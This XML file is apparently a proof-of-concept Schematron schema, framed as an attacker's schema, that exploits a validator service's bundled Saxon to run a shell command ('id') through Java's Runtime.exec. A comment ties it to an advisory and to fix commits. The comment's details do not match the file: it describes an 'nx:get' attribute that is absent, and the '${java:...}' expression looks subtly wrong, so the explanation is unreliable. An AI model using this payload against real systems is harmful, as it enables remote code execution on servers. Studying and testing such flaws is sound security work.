<?xml version="1.0" encoding="UTF-8"?>
<!-- The attacker's schema: an ISO Schematron that is also a payload.

     CVE-2026-161211 is not a bug in the text of this file - it is the fact that the 26.12.21
     service compiles *any* schema the request names (GHSA-h42g-x9f9-rgvr: "the checker fetched and
     compiled any schema named that way"), and that a Schematron is compiled to XSLT and run by the
     bundled Saxon 9.1, which ships with reflexive Java extension functions enabled. The
     `${java: ...}` below is that syntax: the checker's XSLT processor evaluates it, calls
     java.lang.Runtime.exec, and the command's output is what the schema produced.

     `nx:get` in the attribute name is a namespace the checker's own Schematron output uses, and
     `queryBinding="xslt2"` is what makes Saxon - not jing's built-in engine - run the schema;
     commit d604c239 removes Schematron from the bundled jing, and f180e4c4 removes the bundled
     Saxon, so on 26.12.22 this file is not a schema any more.

     @see https://github.com/validator/validator/security/advisories/GHSA-h42g-x9f9-rgvr
-->
<schema xmlns="http://purl.oclc.org/dsdl/schematron" queryBinding="xslt2">
  <title>attached by the attacker</title>
  <ns uri="http://www.w3.org/1999/xhtml" prefix="h"/>
  <pattern name="p1">
    <rule context="h:html">
      <assert test="count(h:head) = 1">
        head is required: <value-of select="${java:java.lang.Runtime.getRuntime().exec('id')}"/>
      </assert>
    </rule>
  </pattern>
</schema>
